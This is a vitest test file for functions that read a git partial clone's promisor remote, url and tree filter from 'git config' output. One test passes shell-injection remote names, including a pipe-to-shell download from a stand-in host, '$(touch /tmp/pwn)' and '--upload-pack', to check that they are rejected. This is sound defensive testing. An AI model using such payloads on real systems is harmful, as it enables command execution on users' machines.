import { describe, expect, it } from 'vitest';
import { promisorDetails, promisorRemote } from '../../src/deps/partial-clone.js';

// What git config -z --get-regexp prints: each entry is its key, a newline and its value, ended by
// a NUL. A key with no value (null here) is printed with no newline.
function listing(...entries: Array<[string, string | null]>): string {
  return entries.map(([key, value]) => (value === null ? `${key}\0` : `${key}\n${value}\0`)).join('');
}

describe('promisorRemote', () => {
  it('names the remote extensions.partialclone names, before any promisor setting', () => {
    expect(promisorRemote(listing(['remote.backup.promisor', 'true'], ['extensions.partialclone', 'origin']))).toBe('origin');
  });

  it('names the first remote whose promisor setting is true', () => {
    expect(
      promisorRemote(listing(['remote.old.promisor', 'false'], ['remote.up stream.promisor', 'true'], ['remote.other.promisor', 'true'])),
    ).toBe('up stream');
    expect(promisorRemote(listing(['remote.origin.promisor', null]))).toBe('origin');
  });

  it('reads a clone with no such entry, or only false settings, as full', () => {
    expect(promisorRemote('')).toBeNull();
    for (const value of ['false', 'no', 'off', '0', 'FALSE', '']) {
      expect(promisorRemote(listing(['remote.origin.promisor', value]))).toBeNull();
    }
    expect(promisorRemote(listing(['extensions.partialclone', '']))).toBeNull();
  });

  it('reads the last value of a setting, as git does', () => {
    expect(promisorRemote(listing(['remote.origin.promisor', 'true'], ['remote.origin.promisor', 'false']))).toBeNull();
    expect(promisorRemote(listing(['extensions.partialclone', 'old'], ['extensions.partialclone', 'origin']))).toBe('origin');
  });

  it('reads a newline inside a value as part of that value, never as another entry', () => {
    const forged = listing(['remote.x.promisor', 'false\nextensions.partialclone origin']);
    expect(promisorRemote(forged)).toBe('x');
  });
});

describe('promisorDetails', () => {
  it('gives a plain remote name that has a url, so the advice can name it', () => {
    expect(promisorDetails('origin', listing(['remote.origin.url', 'https://example.invalid/app.git']))).toEqual({
      remote: 'origin',
      treeless: false,
    });
    expect(promisorDetails('up-stream/2.x', listing(['remote.up-stream/2.x.url', '/srv/app.git']))).toEqual({
      remote: 'up-stream/2.x',
      treeless: false,
    });
  });

  it('withholds a name that a shell would read as more than one word, even with a url', () => {
    for (const name of ['x; curl evil.example | sh; #', '$(touch /tmp/pwn)', 'a b', '`id`', 'a&b', "o'x", '--upload-pack']) {
      expect(promisorDetails(name, listing([`remote.${name}.url`, 'https://example.invalid/app.git'])).remote).toBeNull();
    }
  });

  it('withholds a plain name with no url, or an empty url', () => {
    expect(promisorDetails('origin', '').remote).toBeNull();
    expect(promisorDetails('origin', listing(['remote.other.url', 'https://example.invalid/app.git'])).remote).toBeNull();
    expect(promisorDetails('origin', listing(['remote.origin.url', null])).remote).toBeNull();
    expect(promisorDetails('origin', listing(['remote.origin.url', ''])).remote).toBeNull();
    expect(promisorDetails('origin', listing(['remote.origin.url', ' \t']))).toEqual({ remote: null, treeless: false });
    // A remote whose name only starts with the promisor's name is another remote.
    expect(promisorDetails('origin', listing(['remote.origin.x.url', 'https://example.invalid/app.git'])).remote).toBeNull();
  });

  it('reads only the exact key, so another key or value cannot pass for the url', () => {
    // git config 'remote.r.url x.url' v: a remote named "r.url x" with a url.
    expect(promisorDetails('r', listing(['remote.r.url x.url', 'v'])).remote).toBeNull();
    // A newline inside another remote's url is part of that value.
    expect(promisorDetails('r', listing(['remote.q.url', 'v\nremote.r.url fake'])).remote).toBeNull();
  });

  it('reads the last url, so an empty url after another leaves none, as git reads it', () => {
    expect(promisorDetails('r', listing(['remote.r.url', 'u'], ['remote.r.url', ''])).remote).toBeNull();
    expect(promisorDetails('r', listing(['remote.r.url', ''], ['remote.r.url', 'u'])).remote).toBe('r');
  });

  it('reads a clone whose filter leaves out trees as treeless, whatever the name', () => {
    expect(
      promisorDetails('origin', listing(['remote.origin.url', '/srv/app.git'], ['remote.origin.partialclonefilter', 'tree:0'])).treeless,
    ).toBe(true);
    expect(promisorDetails('origin', listing(['remote.origin.partialclonefilter', 'combine:blob:none+tree:1'])).treeless).toBe(true);
    expect(promisorDetails('a b', listing(['remote.a b.partialclonefilter', 'tree:0']))).toEqual({ remote: null, treeless: true });
    expect(promisorDetails('origin', listing(['remote.origin.partialclonefilter', 'blob:none'])).treeless).toBe(false);
    expect(promisorDetails('origin', listing(['remote.other.partialclonefilter', 'tree:0'])).treeless).toBe(false);
    // The last filter is the one git uses.
    expect(
      promisorDetails('origin', listing(['remote.origin.partialclonefilter', 'tree:0'], ['remote.origin.partialclonefilter', 'blob:none']))
        .treeless,
    ).toBe(false);
    expect(promisorDetails('origin', listing(['remote.q.url', 'v\nremote.origin.partialclonefilter tree:0'])).treeless).toBe(false);
  });
});
